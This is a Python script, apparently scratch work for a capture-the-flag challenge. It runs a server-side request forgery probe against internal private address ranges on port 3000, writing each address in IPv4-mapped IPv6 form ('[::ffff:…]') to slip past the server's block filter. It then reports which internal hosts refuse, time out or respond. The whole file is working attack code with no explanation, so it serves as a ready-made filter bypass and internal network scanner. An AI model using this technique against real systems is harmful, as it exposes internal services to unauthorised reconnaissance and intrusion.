import sys,time,json,concurrent.futures
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe
# candidates: base IPs (network base) to test .1-.4
bases=[]
for b in range(17,32):
    bases.append(f"172.{b}.0.0")
for b in range(0,256,16):
    bases.append(f"192.168.{b}.0")
targets=[]
for base in bases:
    prefix=base.rsplit('.',1)[0]
    for host in [1,2,3,4]:
        targets.append((base, f"{prefix}.{host}"))
def one(item):
    base, ip = item
    u=f"http://[::ffff:{ip}]:3000/"
    st,b=probe(u)
    try:
        j=json.loads(b); err=j.get("error",""); inner=j.get("status"); body=(j.get("body") or "")[:80]
    except Exception:
        err=b[:100]; inner=None; body=""
    kind="REFUSED" if ("Connection refused" in err or "NewConnectionError" in err) else ("TIMEOUT" if ("Timeout" in err or "timed out" in err.lower()) else ("BLOCKED" if "blocked" in err else "RESP"))
    return (base, ip, kind, st, inner, body, err[:100])
print("targets",len(targets),flush=True)
t0=time.time()
with concurrent.futures.ThreadPoolExecutor(max_workers=4) as ex:
    for base, ip, kind, st, inner, body, err in ex.map(one, targets):
        if kind not in ("TIMEOUT","BLOCKED"):
            print(f"HIT {base} {ip} kind={kind} st={st} inner={inner} body={body!r} err={err!r}", flush=True)
print("DONE in %.0fs"%(time.time()-t0))
